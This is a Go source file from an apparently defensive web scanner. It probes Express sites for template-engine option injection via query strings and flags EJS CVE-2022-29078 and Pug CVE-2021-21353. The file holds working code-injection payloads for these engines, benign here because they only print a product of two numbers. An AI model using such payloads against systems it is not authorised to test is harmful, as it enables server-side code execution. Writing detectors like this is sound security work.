package ssti

import (
	"context"
	"fmt"
	"net/http"
	"net/url"
	"strconv"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/facts"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/internal/stack"
	"github.com/adcaudill/yawast2/pkg/finding"
)

// maxRenderOptionPages bounds the pages given render options.
const maxRenderOptionPages = 10

// renderOption is a template engine's option that ends up in the code it
// compiles, set from the query string where an Express app renders a
// page with the query as its data (res.render(view, req.query): Express
// passes the data on as the engine's options).
type renderOption struct {
	engine, cve, name string
	value             func(a, b int) string
}

var renderOptions = []renderOption{
	// EJS before 3.1.7 (CVE-2022-29078): outputFunctionName is written
	// into the compiled function as a variable's name; Express's query
	// parser makes settings[view options] the view's options.
	{"EJS", "CVE-2022-29078", "settings[view options][outputFunctionName]",
		func(a, b int) string { return fmt.Sprintf("x;__append(String(%d*%d));x", a, b) }},
	// Pug's code generator before 3.0.2 (pug 3.0.1, CVE-2021-21353):
	// pretty is written into a string in the compiled function where a
	// mixin is called inside an element.
	{"Pug", "CVE-2021-21353", "pretty",
		func(a, b int) string { return fmt.Sprintf("');pug_html+=String(%d*%d);_=('", a, b) }},
}

// renderOptionPages are the pages to try: one URL per path among the GET
// inputs in the query string (a page whose query fills its template).
func renderOptionPages(env *engine.Env) []*url.URL {
	var out []*url.URL
	seen := map[string]bool{}
	for _, p := range facts.InjectionPoints(env) {
		if p.Method != http.MethodGet || p.Location != inject.LocQuery || !env.AllowsPoint(p) || p.URL == nil ||
			seen[p.URL.Path] || len(out) >= maxRenderOptionPages {
			continue
		}
		seen[p.URL.Path] = true
		out = append(out, p.URL)
	}
	return out
}

// renderOptionsTest gives each page's query each engine's option, set to
// code that prints a product of two random numbers: the product in the
// page, and not in it without the option, means the engine compiled the
// query's option into the page's code.
func renderOptionsTest(ctx context.Context, env *engine.Env) {
	if ex, _ := stack.Of(env).Excludes(stack.Language, "node"); ex {
		return
	}
	for _, page := range renderOptionPages(env) {
		if ctx.Err() != nil {
			return
		}
		if f := renderOptionsPage(ctx, env, page); f != nil {
			env.Emit(*f)
		}
	}
}

func renderOptionsPage(ctx context.Context, env *engine.Env, page *url.URL) *finding.Finding {
	var base *httpx.Exchange
	for _, o := range renderOptions {
		a, b := factors()
		product := strconv.Itoa(a * b)
		if base == nil {
			ex, err := env.HTTP.Get(ctx, page.String())
			if err != nil {
				return nil
			}
			base = ex
		}
		if strings.Contains(string(base.Body), product) {
			continue
		}
		u := *page
		q := u.Query()
		q.Set(o.name, o.value(a, b))
		u.RawQuery = q.Encode()
		ex, err := env.HTTP.Get(ctx, u.String())
		if err != nil || !strings.Contains(string(ex.Body), product) {
			continue
		}
		ev := ex.Evidence()
		ev.Payload = o.name + "=" + o.value(a, b)
		ev.Highlight = product
		ev.Related = append(ev.Related, base.Exchange("Without the option"))
		ev.Data = map[string]string{"engine": o.engine, "technique": "render option from the query string",
			"shown": fmt.Sprintf("the query's %s, code printing %d*%d, was compiled into the page by %s: the product %s "+
				"is in the page (the query is the template's data and its options; %s)", o.name, a, b, o.engine, product, o.cve)}
		return &finding.Finding{RuleID: rule, Confidence: finding.ConfidenceCertain,
			Location: finding.Location{URL: page.String(), Method: http.MethodGet, Parameter: o.name, ParameterIn: "query"},
			Evidence: ev}
	}
	return nil
}
